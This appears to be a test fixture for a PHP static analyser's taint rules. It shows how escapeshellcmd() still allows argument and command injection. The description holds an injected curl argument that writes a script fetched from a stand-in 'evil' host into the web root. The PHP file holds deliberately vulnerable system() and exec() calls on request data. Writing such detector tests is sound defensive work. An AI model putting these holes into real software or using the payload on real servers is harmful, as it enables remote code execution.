===description===
`escapeshellcmd()` escapes shell metacharacters but doesn't quote, so request data inside it can
still add arguments: `curl $url` with `$url = '-o /var/www/x.php http://evil/'` writes a script.
Data that starts the command picks the program. Quoting the value with `escapeshellarg()`
first, or a fixed command, isn't reported.
===config===
<mir>
  <issueHandlers>
    <MixedArgument errorLevel="suppress"/>
    <MixedArrayAccess errorLevel="suppress"/>
    <MixedAssignment errorLevel="suppress"/>
    <MixedOperand errorLevel="suppress"/>
    <UnusedVariable errorLevel="suppress"/>
  </issueHandlers>
</mir>
===file===
<?php
function arguments(): void {
    system(escapeshellcmd('curl ' . (string) $_GET['url']));
//  ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^ TaintedCommandArgument: Tainted command argument can start with '-' — possible argument injection
}

function program(): void {
    exec(escapeshellcmd((string) $_GET['cmd']));
//  ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^ TaintedShell: Tainted shell command — possible command injection
}

function quoted(): void {
    system(escapeshellcmd('curl -- ' . escapeshellarg((string) $_GET['url'])));
    system(escapeshellcmd('uptime'));
}
